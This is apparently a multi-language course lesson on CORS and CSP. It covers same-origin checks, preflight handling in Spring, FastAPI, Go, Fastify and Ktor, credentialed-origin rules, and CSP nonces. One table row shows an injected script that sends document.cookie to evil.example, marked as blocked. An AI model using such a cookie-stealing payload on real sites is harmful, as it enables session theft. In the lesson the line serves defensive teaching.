+++
title = "CORS and CSP"
npc = "Sentinel Bráulio"
hello = [
  "From the arrow slits I see who arrives and from which gate.",
  "An outside messenger can leave the letter. Reading the reply takes my signal.",
]
after = "List in hand, signal only for those on it, and no script without today's mark."

[techniques.explicit-origins]
name = "Fixed origin list"
desc = "Allow-Origin only for listed origins, never the reflected Origin nor * with credentials."

[techniques.cors-before-auth]
name = "CORS before authentication"
desc = "CORS acts before authentication and answers the preflight, which arrives without a token (in Spring Security, http.cors() in the chain)."

[techniques.csp-nonce]
name = "CSP with nonce"
desc = "script-src with a fresh nonce per response: only the marked script runs, the injected one stays out."
+++

# The browser is the one that blocks

- An origin is scheme + host + port. JavaScript can send to another origin, but only reads the response if the server allows it.
- CORS loosens the browser's rule. Curl and Postman have no CORS, and they don't protect the server.
- A 401 or 500 without the CORS headers shows up as a "CORS error": check the real status first.
- CORS protects reading, not writing: a simple POST arrives and runs.

## ideia.md

```md
# The browser is the one that blocks
- **Origin** = scheme + host + port. `api.shop.example.com` is already a different origin from `shop.example.com`.
- JavaScript can **send** to another origin, but cannot **read** the response.
- **CORS** (Cross-Origin Resource Sharing) is the server loosening that with `Access-Control-Allow-Origin`.
- It's the front desk: the courier leaves the package, but only goes up with notice.
- Curl, Postman and server-to-server calls have no CORS.
- A 401 or 500 without that header also becomes a "CORS error".
- CORS protects reading, not writing: a simple POST (form or plain text, no preflight) arrives and runs. That is the job of **CSRF** (Cross-Site Request Forgery) protection.
```

```notes
6 = "Without a browser there is no Origin, preflight or blocking."
```

```panel
kind = "table"
title = "Page at https://shop.example.com calls…"
header = ["Destination", "Same origin?", "Why"]
rows = [
  ["`https://shop.example.com/api`", "yes", "same scheme, host and port"],
  ["`https://api.shop.example.com`", "no", "different host"],
  ["`http://shop.example.com`", "no", "different scheme"],
  ["`https://shop.example.com:8443`", "no", "different port"],
]
```

## Origin.java

```java
import java.net.URI;

public class Origin {
    static String origin(String url) {
        URI u = URI.create(url);
        int p = u.getPort() != -1 ? u.getPort()
            : u.getScheme().equals("https") ? 443 : 80;
        return u.getScheme() + "://" + u.getHost()
            + ":" + p;
    }

    public static void main(String[] args) {
        String page = "https://shop.example.com";
        for (String target : new String[] {
                "https://shop.example.com/api/orders",
                "https://api.shop.example.com/orders",
                "http://shop.example.com/orders",
                "https://shop.example.com:8443/orders"})
            System.out.println(target + "\n  same origin? "
                + origin(page).equals(origin(target)));
    }
}
```

```output
https://shop.example.com/api/orders
  same origin? true
https://api.shop.example.com/orders
  same origin? false
http://shop.example.com/orders
  same origin? false
https://shop.example.com:8443/orders
  same origin? false
```

```notes
6 = "With no port in the URL, the scheme's default applies: 443 for https."
```

```python name=origin.py
from urllib.parse import urlsplit


def origin(url: str) -> str:
    u = urlsplit(url)
    port = u.port or (443 if u.scheme == "https" else 80)
    return f"{u.scheme}://{u.hostname}:{port}"


page = "https://shop.example.com"
for target in ["https://shop.example.com/api/orders",
               "https://api.shop.example.com/orders",
               "http://shop.example.com/orders",
               "https://shop.example.com:8443/orders"]:
    same = origin(page) == origin(target)
    print(f"{target}\n  same origin? {same}")
```

```output
https://shop.example.com/api/orders
  same origin? True
https://api.shop.example.com/orders
  same origin? False
http://shop.example.com/orders
  same origin? False
https://shop.example.com:8443/orders
  same origin? False
```

```notes
6 = "With no port in the URL, `u.port` is None and the scheme's default applies: 443 for https."
```

```go name=origin.go
package main

import (
	"fmt"
	"log"
	"net/url"
)

func origin(address string) string {
	u, err := url.Parse(address)
	if err != nil {
		log.Fatal(err)
	}
	p := u.Port()
	if p == "" {
		p = "80"
		if u.Scheme == "https" {
			p = "443"
		}
	}
	return u.Scheme + "://" + u.Hostname() + ":" + p
}

func main() {
	page := "https://shop.example.com"
	for _, target := range []string{
		"https://shop.example.com/api/orders",
		"https://api.shop.example.com/orders",
		"http://shop.example.com/orders",
		"https://shop.example.com:8443/orders",
	} {
		fmt.Printf("%s\n  same origin? %t\n",
			target, origin(page) == origin(target))
	}
}
```

```output
https://shop.example.com/api/orders
  same origin? true
https://api.shop.example.com/orders
  same origin? false
http://shop.example.com/orders
  same origin? false
https://shop.example.com:8443/orders
  same origin? false
```

```notes
18 = "With no port in the URL, the scheme's default applies: 443 for https."
```

```typescript name=origin.ts
const page = "https://shop.example.com";

for (const target of [
  "https://shop.example.com/api/orders",
  "https://api.shop.example.com/orders",
  "http://shop.example.com/orders",
  "https://shop.example.com:8443/orders",
]) {
  const same = new URL(target).origin === page;
  console.log(`${target}\n  same origin? ${same}`);
}
```

```output
https://shop.example.com/api/orders
  same origin? true
https://api.shop.example.com/orders
  same origin? false
http://shop.example.com/orders
  same origin? false
https://shop.example.com:8443/orders
  same origin? false
```

```notes
9 = "`URL`'s `origin` already drops the scheme's default port: 443 for https."
```

```kotlin name=origin.kt
import java.net.URI

fun origin(url: String): String {
    val u = URI.create(url)
    val port = when {
        u.port != -1 -> u.port
        u.scheme == "https" -> 443
        else -> 80
    }
    return "${u.scheme}://${u.host}:$port"
}

fun main() {
    val page = "https://shop.example.com"
    listOf(
        "https://shop.example.com/api/orders",
        "https://api.shop.example.com/orders",
        "http://shop.example.com/orders",
        "https://shop.example.com:8443/orders",
    ).forEach {
        println("$it\n  same origin? ${origin(page) == origin(it)}")
    }
}
```

```output
https://shop.example.com/api/orders
  same origin? true
https://api.shop.example.com/orders
  same origin? false
http://shop.example.com/orders
  same origin? false
https://shop.example.com:8443/orders
  same origin? false
```

```notes
6 = "With no port in the URL, the scheme's default applies: 443 for https."
```

## incidente-frete.log

{{quiz:c1-incident-1}}

# The preflight and the Spring chain

- A simple request goes straight out. PUT, DELETE, application/json or Authorization send an OPTIONS first, with no cookie or token.
- In Spring the CORS processor answers the preflight, never the controller. Not on the list: 403.
- Since the preflight carries no token, CORS runs in the Security chain before authentication: http.cors().

## ideia.md

```md
# The browser asks first
- **Simple** is what a form could already do: GET, HEAD or POST of a form or text. It goes straight out.
- PUT, DELETE, `application/json` or `Authorization`: an `OPTIONS` goes first, the **preflight**.
- It's the intercom: the doorman confirms before the letter goes up.
- That `OPTIONS` goes **without cookie and without token**.
- The CORS filter answers it, not the controller.
- In Spring Security, `http.cors()` puts CORS in the chain before authentication. Without it, the tokenless preflight gets a 401 before reaching any `@CrossOrigin`.
```

```panel
kind = "table"
title = "Preflight side by side"
header = ["Browser asks", "Server answers (200)"]
rows = [
  ["`OPTIONS /api/orders`", "`Access-Control-Allow-Origin: https://shop.example.com`"],
  ["`Origin: https://shop.example.com`", "`Access-Control-Allow-Methods: GET,POST,PUT`"],
  ["`Access-Control-Request-Method: POST`", "`Access-Control-Allow-Headers: content-type`"],
  ["`Access-Control-Request-Headers: content-type`", "`Access-Control-Allow-Credentials: true`"],
  ["no cookie, no token", "`Access-Control-Max-Age: 3600` and `Vary: Origin`"],
]
```

## Preflight.java

```java
import org.springframework.web.cors.*;
import org.springframework.mock.web.*;

public class Preflight {
    static void attempt(CorsConfiguration cfg, String org,
            String hdr) throws Exception {
        var req = new MockHttpServletRequest(
            "OPTIONS", "/api/orders");
        req.addHeader("Origin", org);
        req.addHeader("Access-Control-Request-Method",
            "POST");
        req.addHeader("Access-Control-Request-Headers",
            hdr);
        var res = new MockHttpServletResponse();
        boolean pre = CorsUtils.isPreFlightRequest(req);
        new DefaultCorsProcessor()
            .processRequest(cfg, req, res);
        String ao = res.getHeader(
            "Access-Control-Allow-Origin");
        System.out.println(org + " " + hdr);
        System.out.println("  preflight=" + pre
            + " status=" + res.getStatus()
            + " Allow-Origin=" + ao);
    }

    public static void main(String[] a)
            throws Exception {
        var cfg = new CorsConfiguration();
        cfg.addAllowedOrigin("https://shop.example.com");
        cfg.addAllowedMethod("GET");
        cfg.addAllowedMethod("POST");
        cfg.addAllowedMethod("PUT");
        cfg.addAllowedHeader("Content-Type");
        cfg.setAllowCredentials(true);
        attempt(cfg, "https://shop.example.com",
            "content-type");
        attempt(cfg, "https://shop.example.com",
            "authorization");
        attempt(cfg, "https://evil.example",
            "content-type");
    }
}
```

```output
https://shop.example.com content-type
  preflight=true status=200 Allow-Origin=https://shop.example.com
https://shop.example.com authorization
  preflight=true status=403 Allow-Origin=null
https://evil.example content-type
  preflight=true status=403 Allow-Origin=null
```

```notes
15 = "It's a preflight if it is OPTIONS + Origin + Access-Control-Request-Method."
17 = "The 403s come from the processor: in real life the browser doesn't even send the actual request."
33 = "Only content-type is on the list. A requested header outside it, or an origin outside allowedOrigins, gets a 403."
```

## incidente-header.log

{{quiz:c2-incident-1}}

# The preflight and CORSMiddleware {track=python}

- A simple request goes straight out. PUT, DELETE, application/json or Authorization send an OPTIONS first, with no cookie or token.
- In FastAPI, CORSMiddleware answers the preflight before the route. Not on the list: 400.
- Since the preflight carries no token, CORS wraps authentication: it is added after it.

## ideia.md

```md
# The browser asks first
- **Simple** is what a form could already do: GET, HEAD or POST of a form or text. It goes straight out.
- PUT, DELETE, `application/json` or `Authorization`: an `OPTIONS` goes first, the **preflight**.
- It's the intercom: the doorman confirms before the letter goes up.
- That `OPTIONS` goes **without cookie and without token**.
- In FastAPI, Starlette's `CORSMiddleware` answers it, before any route or dependency.
- `add_middleware` wraps from the outside: the last one added runs first. Add CORS after the authentication middleware.
- `max_age` says for how many seconds the browser may reuse the preflight answer. The default is 600.
```

```panel
kind = "flow"
title = "The order of the chain"
steps = [
  "request arrives",
  "CORSMiddleware: preflight? answer and stop",
  "auth: check the token",
  "route",
]
```

## preflight.py

```python
from fastapi import FastAPI, Request, Response
from fastapi.middleware.cors import CORSMiddleware
from fastapi.testclient import TestClient

SHOP = "https://shop.example.com"


async def auth(request: Request, call_next) -> Response:
    if "authorization" not in request.headers:
        return Response(status_code=401)
    return await call_next(request)


def build(auth_outside: bool) -> FastAPI:
    app = FastAPI()
    if not auth_outside:
        app.middleware("http")(auth)
    app.add_middleware(
        CORSMiddleware,
        allow_origins=[SHOP],
        allow_methods=["GET", "POST", "PUT"],
        allow_headers=["content-type"],
        allow_credentials=True,
    )
    if auth_outside:  # added last, so it runs first
        app.middleware("http")(auth)
    return app


def attempt(app: FastAPI, origin: str, header: str) -> None:
    r = TestClient(app).options("/api/orders", headers={
        "Origin": origin,
        "Access-Control-Request-Method": "POST",
        "Access-Control-Request-Headers": header,
    })
    allowed = r.headers.get("access-control-allow-origin")
    print(origin, header)
    print(f"  status={r.status_code} Allow-Origin={allowed}")


app = build(auth_outside=False)
attempt(app, SHOP, "content-type")
attempt(app, SHOP, "authorization")
attempt(app, "https://evil.example", "content-type")
print("-- auth outside CORS --")
attempt(build(auth_outside=True), SHOP, "content-type")
```

```output
https://shop.example.com content-type
  status=200 Allow-Origin=https://shop.example.com
https://shop.example.com authorization
  status=400 Allow-Origin=https://shop.example.com
https://evil.example content-type
  status=400 Allow-Origin=None
-- auth outside CORS --
https://shop.example.com content-type
  status=401 Allow-Origin=None
```

```notes
18 = "`CORSMiddleware` answers the preflight by itself: 200 if it passes, 400 if not."
22 = "Starlette always adds Accept, Accept-Language, Content-Language and Content-Type to this list."
36 = "The 400 for a refused header still carries Allow-Origin; the browser blocks it anyway, because a preflight needs a 2xx status."
25 = "Order matters: here auth stops the OPTIONS before CORS can answer."
```

## incidente-origem.log

{{quiz:c2-incident-4}}

# The preflight and the CORS middleware {track=go}

- A simple request goes straight out. PUT, DELETE, application/json or Authorization send an OPTIONS first, with no cookie or token.
- net/http ships no CORS: a middleware answers the preflight before the handler. Not on the list: 403.
- Since the preflight carries no token, CORS wraps authentication, not the other way round.

## ideia.md

```md
# The browser asks first
- **Simple** is what a form could already do: GET, HEAD or POST of a form or text. It goes straight out.
- PUT, DELETE, `application/json` or `Authorization`: an `OPTIONS` goes first, the **preflight**.
- It's the intercom: the doorman confirms before the letter goes up.
- That `OPTIONS` goes **without cookie and without token**.
- In Go a **middleware** answers it, a function that takes an `http.Handler` and returns another that wraps it.
- `cors(auth(api))`: CORS runs first. The other way round, the tokenless preflight stops at authentication.
- `Access-Control-Max-Age` says for how many seconds the browser may reuse the preflight answer.
```

```panel
kind = "flow"
title = "The order of the chain"
steps = [
  "request arrives",
  "cors: preflight? answer and stop",
  "auth: check the token",
  "handler",
]
```

## preflight.go

```go
package main

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
)

const shop = "https://shop.example.com"

var methods = []string{"GET", "POST", "PUT"}

func headersOK(asked string) bool {
	for h := range strings.SplitSeq(asked, ",") {
		h = strings.TrimSpace(h)
		if h != "" && !strings.EqualFold(h, "content-type") {
			return false
		}
	}
	return true
}

func allow(w http.ResponseWriter, origin string) {
	w.Header().Set("Access-Control-Allow-Origin", origin)
	w.Header().Set("Access-Control-Allow-Credentials", "true")
}

func cors(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		origin := r.Header.Get("Origin")
		method := r.Header.Get("Access-Control-Request-Method")
		w.Header().Add("Vary", "Origin")
		if r.Method == http.MethodOptions && method != "" {
			h := r.Header.Get("Access-Control-Request-Headers")
			if origin != shop || !headersOK(h) ||
				!slices.Contains(methods, method) {
				w.WriteHeader(http.StatusForbidden)
				return
			}
			allow(w, origin)
			w.Header().Set("Access-Control-Allow-Methods",
				strings.Join(methods, ", "))
			w.Header().Set("Access-Control-Allow-Headers", h)
			w.WriteHeader(http.StatusNoContent)
			return
		}
		if origin == shop {
			allow(w, origin)
		}
		next.ServeHTTP(w, r)
	})
}

func auth(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") == "" {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		next.ServeHTTP(w, r)
	})
}

func attempt(h http.Handler, origin, hdr string) {
	r := httptest.NewRequest("OPTIONS", "/api/orders", nil)
	r.Header.Set("Origin", origin)
	r.Header.Set("Access-Control-Request-Method", "POST")
	r.Header.Set("Access-Control-Request-Headers", hdr)
	w := httptest.NewRecorder()
	h.ServeHTTP(w, r)
	fmt.Println(origin, hdr)
	fmt.Printf("  status=%d Allow-Origin=%q\n", w.Code,
		w.Header().Get("Access-Control-Allow-Origin"))
}

func main() {
	api := http.NotFoundHandler()
	h := cors(auth(api))
	attempt(h, shop, "content-type")
	attempt(h, shop, "authorization")
	attempt(h, "https://evil.example", "content-type")
	fmt.Println("-- auth outside cors --")
	attempt(auth(cors(api)), shop, "content-type")
}
```

```output
https://shop.example.com content-type
  status=204 Allow-Origin="https://shop.example.com"
https://shop.example.com authorization
  status=403 Allow-Origin=""
https://evil.example content-type
  status=403 Allow-Origin=""
-- auth outside cors --
https://shop.example.com content-type
  status=401 Allow-Origin=""
```

```notes
35 = "It's a preflight if it is OPTIONS with Access-Control-Request-Method."
39 = "Origin, method or header not on the list: 403, with no Allow-Origin."
85 = "Order matters: auth stops the OPTIONS before CORS can answer."
```

## incidente-rota.log

{{quiz:c2-incident-2}}

# The preflight and CORS in Fastify {track=js-ts}

- A simple request goes straight out. PUT, DELETE, application/json or Authorization send an OPTIONS first, with no cookie or token.
- Here a Fastify `onRequest` hook, written by hand, answers the preflight before the handler. Not on the list: 403.
- Since the preflight carries no token, the CORS hook is registered before the authentication one.

## ideia.md

```md
# The browser asks first
- **Simple** is what a form could already do: GET, HEAD or POST of a form or text. It goes straight out.
- PUT, DELETE, `application/json` or `Authorization`: an `OPTIONS` goes first, the **preflight**.
- It's the intercom: the doorman confirms before the letter goes up.
- That `OPTIONS` goes **without cookie and without token**.
- In Fastify an `onRequest` **hook** answers it: a function that runs before the handler. It can end the request right there.
- Hooks run in the order they were registered. CORS first: if authentication comes before it, the tokenless preflight stops there.
- `Access-Control-Max-Age` says for how many seconds the browser may reuse the preflight answer.
```

```panel
kind = "flow"
title = "The order of the hooks"
steps = [
  "request arrives",
  "cors: preflight? answer and stop",
  "auth: check the token",
  "handler",
]
```

## preflight.ts

```typescript
import Fastify from "fastify";

const shop = "https://shop.example.com";
const methods = ["GET", "POST", "PUT"];

const headersOk = (asked = ""): boolean =>
  asked.split(",").map((h) => h.trim().toLowerCase())
    .every((h) => h === "" || h === "content-type");

function build(corsFirst: boolean) {
  const app = Fastify();
  const cors = () => app.addHook("onRequest", async (req, res) => {
    const { origin } = req.headers;
    const askedMethod = req.headers["access-control-request-method"];
    const asked = req.headers["access-control-request-headers"];
    res.header("vary", "Origin");
    const preflight = req.method === "OPTIONS" && askedMethod;
    if (preflight && (origin !== shop || !headersOk(asked)
        || !methods.includes(askedMethod)))
      return res.code(403).send();
    if (origin !== shop) return;
    res.header("access-control-allow-origin", origin);
    res.header("access-control-allow-credentials", "true");
    if (!preflight) return;
    res.header("access-control-allow-methods", methods.join(", "));
    res.header("access-control-allow-headers", asked);
    return res.code(204).send();
  });
  const auth = () => app.addHook("onRequest", async (req, res) => {
    if (!req.headers.authorization) return res.code(401).send();
  });
  // hooks run in the order they were registered
  for (const hook of corsFirst ? [cors, auth] : [auth, cors])
    hook();
  app.post("/api/orders", async () => "ok");
  return app;
}

async function attempt(app: ReturnType<typeof build>,
    origin: string, hdr: string): Promise<void> {
  const res = await app.inject({
    method: "OPTIONS",
    url: "/api/orders",
    headers: {
      origin,
      "access-control-request-method": "POST",
      "access-control-request-headers": hdr,
    },
  });
  const allowed = res.headers["access-control-allow-origin"];
  console.log(origin, hdr);
  console.log(`  status=${res.statusCode}`
    + ` Allow-Origin=${JSON.stringify(allowed ?? "")}`);
}

const app = build(true);
await attempt(app, shop, "content-type");
await attempt(app, shop, "authorization");
await attempt(app, "https://evil.example", "content-type");
console.log("-- auth before cors --");
await attempt(build(false), shop, "content-type");
```

```output
https://shop.example.com content-type
  status=204 Allow-Origin="https://shop.example.com"
https://shop.example.com authorization
  status=403 Allow-Origin=""
https://evil.example content-type
  status=403 Allow-Origin=""
-- auth before cors --
https://shop.example.com content-type
  status=401 Allow-Origin=""
```

```notes
17 = "It's a preflight if it is OPTIONS with Access-Control-Request-Method."
20 = "Origin, method or header not on the list: 403, with no Allow-Origin."
33 = "Registration order is execution order."
```

## incidente-preflight.log

{{quiz:c2-incident-3}}

# The preflight and CORS in Ktor {track=kotlin}

- A simple request goes straight out. PUT, DELETE, application/json or Authorization send an OPTIONS first, with no cookie or token.
- Here a Ktor plugin, written by hand, answers the preflight before the route. Not on the list: 403.
- Since the preflight carries no token, the CORS plugin is installed before the authentication one.

## ideia.md

```md
# The browser asks first
- **Simple** is what a form could already do: GET, HEAD or POST of a form or text. It goes straight out.
- PUT, DELETE, `application/json` or `Authorization`: an `OPTIONS` goes first, the **preflight**.
- It's the intercom: the doorman confirms before the letter goes up.
- That `OPTIONS` goes **without cookie and without token**.
- In Ktor a **plugin** with `onCall` answers it: code that runs before the route.
- Plugins run in the order they were installed, and responding doesn't stop the chain: each one checks `call.isHandled`. CORS first: if authentication comes before it, the tokenless preflight stops there.
- `Access-Control-Max-Age` says for how many seconds the browser may reuse the preflight answer.
```

```panel
kind = "flow"
title = "The order of the plugins"
steps = [
  "request arrives",
  "cors: preflight? answer it",
  "auth: not answered yet? check the token",
  "route",
]
```

## preflight.kt

```kotlin
import io.ktor.client.request.*
import io.ktor.http.*
import io.ktor.server.application.*
import io.ktor.server.request.httpMethod
import io.ktor.server.response.*
import io.ktor.server.testing.*

val Cors = createApplicationPlugin("Cors") {
    val origins = setOf("https://shop.example.com")
    val methods = setOf("GET", "POST", "PUT")
    val headers = setOf("content-type")
    onCall { call ->
        if (call.isHandled) return@onCall
        val sent = call.request.headers
        val from = sent["Origin"] ?: return@onCall
        val method = sent["Access-Control-Request-Method"]
        val preflight = method != null &&
            call.request.httpMethod == HttpMethod.Options
        val wanted = sent["Access-Control-Request-Headers"]
            ?.split(",").orEmpty()
        val refused = from !in origins || preflight &&
            (method !in methods || !headers.containsAll(wanted))
        if (refused) {
            call.respond(HttpStatusCode.Forbidden)
            return@onCall
        }
        val reply = call.response.headers
        reply.append("Access-Control-Allow-Origin", from)
        reply.append("Access-Control-Allow-Credentials", "true")
        reply.append("Vary", "Origin")
        if (preflight) {
            reply.append("Access-Control-Allow-Methods",
                methods.joinToString())
            reply.append("Access-Control-Allow-Headers",
                headers.joinToString())
            call.respond(HttpStatusCode.OK)
        }
    }
}

val Auth = createApplicationPlugin("Auth") {
    onCall { call ->
        // responding doesn't end the pipeline: check it
        if (call.isHandled) return@onCall
        if (call.request.headers["Authorization"] == null)
            call.respond(HttpStatusCode.Unauthorized)
    }
}

fun attempt(
    from: String, header: String,
    vararg plugins: ApplicationPlugin<Unit>,
) = testApplication {
    plugins.forEach { install(it) }
    val res = client.options("/api/orders") {
        header("Origin", from)
        header("Access-Control-Request-Method", "POST")
        header("Access-Control-Request-Headers", header)
    }
    val allow = res.headers["Access-Control-Allow-Origin"]
    println("$from $header")
    println("  ${plugins[0].key.name} first:" +
        " status=${res.status.value} Allow-Origin=$allow")
}

fun main() {
    val shop = "https://shop.example.com"
    attempt(shop, "content-type", Cors, Auth)
    attempt(shop, "authorization", Cors, Auth)
    attempt("https://evil.example", "content-type", Cors, Auth)
    attempt(shop, "content-type", Auth, Cors)
}
```

```output
https://shop.example.com content-type
  Cors first: status=200 Allow-Origin=https://shop.example.com
https://shop.example.com authorization
  Cors first: status=403 Allow-Origin=null
https://evil.example content-type
  Cors first: status=403 Allow-Origin=null
https://shop.example.com content-type
  Auth first: status=401 Allow-Origin=null
```

```notes
17 = "It's a preflight if it is OPTIONS with Access-Control-Request-Method."
24 = "Origin, method or header not on the list: 403, with no Allow-Origin."
71 = "The order of the arguments is the order of installation."
```

## incidente-deploy.log

{{quiz:c2-incident-5}}

# Credentials require an explicit origin

- With a cookie or Authorization, the browser demands the exact origin and Allow-Credentials: true. The * is refused.
- Spring throws IllegalArgumentException for * with credentials. For subdomains, allowedOriginPatterns.
- Reflecting the Origin with credentials lets any site read the logged-in user's data. Answer only a fixed list.

## ideia.md

```md
# With credentials, the badge has a name
- With a cookie or `Authorization`, `Access-Control-Allow-Origin` carries the **exact** origin, and `Allow-Credentials: true` comes along.
- Allowing any site with credentials would let anyone read the data of whoever is logged in.
- Variable subdomains: `allowedOriginPatterns("https://*.shop.example.com")` returns the exact origin received.
- If the response varies with the origin, `Vary: Origin` goes along. Spring already adds it.
- The cookie doesn't depend on CORS: a form from another site goes out without a preflight and carries it along, unless the cookie is `SameSite=Lax` or `Strict`.
```

```notes
5 = "Without it, a CDN (Content Delivery Network) may serve evil.example the response made for the shop."
```

## armadilha.java

{{quiz:c3-trap-1}}

## Credentials.java

```java
import org.springframework.web.cors.CorsConfiguration;

public class Credentials {
    public static void main(String[] args) {
        var wrong = new CorsConfiguration();
        wrong.addAllowedOrigin("*");
        wrong.setAllowCredentials(true);
        try {
            wrong.checkOrigin("https://shop.example.com");
        } catch (IllegalArgumentException e) {
            System.out.println("1) " + e.getMessage());
        }

        var right = new CorsConfiguration();
        right.addAllowedOriginPattern(
            "https://*.shop.example.com");
        right.setAllowCredentials(true);
        System.out.println("2) " + right.checkOrigin(
            "https://admin.shop.example.com"));
        System.out.println("3) " + right.checkOrigin(
            "https://evil.example"));
    }
}
```

```output
1) When allowCredentials is true, allowedOrigins cannot contain the special value "*" since that cannot be set on the "Access-Control-Allow-Origin" response header. To allow credentials to a set of origins, list them explicitly or consider using "allowedOriginPatterns" instead.
2) https://admin.shop.example.com
3) null
```

```notes
20 = "null means: without Allow-Origin, the browser hides the response."
```

```python name=credentials.py
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from fastapi.testclient import TestClient


def allow_origin(origin: str, **rules) -> str | None:
    app = FastAPI()
    app.add_middleware(
        CORSMiddleware, allow_credentials=True, **rules)
    r = TestClient(app).options("/", headers={
        "Origin": origin,
        "Access-Control-Request-Method": "GET",
    })
    return r.headers.get("access-control-allow-origin")


print("1)", allow_origin("https://evil.example",
                         allow_origins=["*"]))

SUBDOMAINS = r"https://[a-z0-9-]+\.shop\.example\.com"
print("2)", allow_origin("https://admin.shop.example.com",
                         allow_origin_regex=SUBDOMAINS))
print("3)", allow_origin("https://evil.example",
                         allow_origin_regex=SUBDOMAINS))
```

```output
1) https://evil.example
2) https://admin.shop.example.com
3) None
```

```notes
17 = "Starlette doesn't refuse `*` with credentials: it answers with whatever origin asked, so any site can read."
20 = "The regex has to match the whole origin, and `[a-z0-9-]+` is one name only, stricter than `.*`."
23 = "None: without Allow-Origin, the browser hides the response."
```

```go name=credentials.go
package main

import (
	"errors"
	"fmt"
	"net/url"
	"strings"
)

type Policy struct {
	origin      string // exact, "*" or "https://*.domain"
	credentials bool
}

// answers the request: the allowed origin, or ""
func (p Policy) allowed(origin string) (string, error) {
	if p.origin == "*" && p.credentials {
		return "", errors.New(`"*" can't go with credentials: list the origins`)
	}
	domain, wildcard := strings.CutPrefix(p.origin, "https://*")
	if wildcard {
		u, err := url.Parse(origin)
		if err == nil && u.Scheme == "https" &&
			strings.HasSuffix(u.Host, domain) {
			return origin, nil
		}
		return "", nil
	}
	if origin == p.origin {
		return origin, nil
	}
	return "", nil
}

func main() {
	wrong := Policy{"*", true}
	_, err := wrong.allowed("https://shop.example.com")
	fmt.Println("1)", err)

	right := Policy{"https://*.shop.example.com", true}
	a, _ := right.allowed("https://admin.shop.example.com")
	fmt.Printf("2) %q\n", a)
	b, _ := right.allowed("https://evil.example")
	fmt.Printf("3) %q\n", b)
}
```

```output
1) "*" can't go with credentials: list the origins
2) "https://admin.shop.example.com"
3) ""
```

```notes
17 = "Go's standard library ships no CORS: rejecting \"*\" with credentials is your job."
24 = "The suffix keeps the dot: without it, evilshop.example.com would pass."
44 = "Empty means: without Allow-Origin, the browser hides the response."
```

```typescript name=credentials.ts
type Policy = {
  origin: string; // exact, "*" or "https://*.domain"
  credentials: boolean;
};

// answers the request: the allowed origin, or ""
function allowed(p: Policy, origin: string): string {
  if (p.origin === "*" && p.credentials)
    throw new Error(
      `"*" can't go with credentials: list the origins`);
  if (p.origin.startsWith("https://*")) {
    const domain = p.origin.slice("https://*".length);
    const u = URL.parse(origin);
    return u?.protocol === "https:" && u.host.endsWith(domain)
      ? origin : "";
  }
  return origin === p.origin ? origin : "";
}

const wrong = { origin: "*", credentials: true };
try {
  allowed(wrong, "https://shop.example.com");
} catch (e) {
  console.log("1)", (e as Error).message);
}

const right = {
  origin: "https://*.shop.example.com", credentials: true,
};
const a = allowed(right, "https://admin.shop.example.com");
console.log("2)", JSON.stringify(a));
const b = allowed(right, "https://evil.example");
console.log("3)", JSON.stringify(b));
```

```output
1) "*" can't go with credentials: list the origins
2) "https://admin.shop.example.com"
3) ""
```

```notes
8 = "This CORS is by hand: rejecting \"*\" with credentials is your job."
14 = "The suffix keeps the dot: without it, evilshop.example.com would pass."
17 = "Empty means: without Allow-Origin, the browser hides the response."
```

```kotlin name=credentials.kt
// origin: exact, "*" or "https://*.domain"
class Policy(val origin: String, val credentials: Boolean) {
    init {
        require(origin != "*" || !credentials) {
            "\"*\" can't go with credentials: list the origins"
        }
    }

    // the origin to answer with, or null
    fun allowed(asked: String): String? {
        if (!origin.startsWith("https://*"))
            return asked.takeIf { it == origin }
        val domain = origin.removePrefix("https://*")
        return asked.takeIf {
            it.startsWith("https://") && it.endsWith(domain)
        }
    }
}

fun main() {
    try {
        Policy("*", true)
    } catch (e: IllegalArgumentException) {
        println("1) ${e.message}")
    }

    val right = Policy("https://*.shop.example.com", true)
    println("2) " +
        right.allowed("https://admin.shop.example.com"))
    println("3) " + right.allowed("https://evil.example"))
}
```

```output
1) "*" can't go with credentials: list the origins
2) https://admin.shop.example.com
3) null
```

```notes
4 = "This CORS is by hand: rejecting \"*\" with credentials is your job."
15 = "The suffix keeps the dot: without it, evilshop.example.com would pass."
30 = "null means: without Allow-Origin, the browser hides the response."
```

# CSP: only a marked script runs

- XSS is user text turning into code. Escaping output is the main defense and CSP is the second layer.
- An injected inline script doesn't run without unsafe-inline. The legitimate one carries a fresh nonce on every response.
- default-src doesn't cover form-action or frame-ancestors. A service that only returns JSON closes everything: default-src 'none'.
- In production: Report-Only first, fix, only then enforce. Spring Security doesn't send CSP.

## ideia.md

```md
# Only a marked script runs
- **XSS** (Cross-Site Scripting) is user text turning into code. Escaping output comes first.
- **CSP** (Content Security Policy) is a header: where the page loads scripts, images and connections from.
- It's the guest list: an inline script without today's nonce doesn't get in.
- The **nonce** is new on every response. A fixed one is a password published on the page.
- `'unsafe-inline'` in `script-src`, without a nonce, allows every inline script, including the injected one.
- To start out, `Content-Security-Policy-Report-Only`: the browser reports violations without blocking anything.
- `form-action` and `frame-ancestors` don't inherit from `default-src`.
- A service that only returns **JSON** (JavaScript Object Notation): `default-src 'none'; frame-ancestors 'none'`.
```

```panel
kind = "table"
title = "With this page's CSP"
caption = "`Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; form-action 'self'; frame-ancestors 'none'`"
header = ["Script", "Result"]
rows = [
  ["`<script nonce=\"r4nd0m\">startCheckout()</script>`", "runs"],
  ["`<script>fetch('https://evil.example?c='+document.cookie)</script>`", "blocked"],
]
```

## Nonce.java

```java
import java.security.SecureRandom;
import java.util.Base64;

public class Nonce {
    static final SecureRandom RND = new SecureRandom();

    static String nonce() {
        byte[] b = new byte[16];
        RND.nextBytes(b);
        return Base64.getEncoder().encodeToString(b);
    }

    static String csp(String nonce) {
        return "script-src 'self' 'nonce-" + nonce
            + "'; form-action 'self'; "
            + "frame-ancestors 'none'";
    }

    public static void main(String[] args) {
        String a = nonce(), b = nonce();
        System.out.println("length: " + a.length());
        System.out.println("in header? "
            + csp(a).contains("'nonce-" + a + "'"));
        System.out.println("equal? " + a.equals(b));
    }
}
```

```output
length: 24
in header? true
equal? false
```

```notes
9 = "SecureRandom, not Random: the nonce can't be predictable."
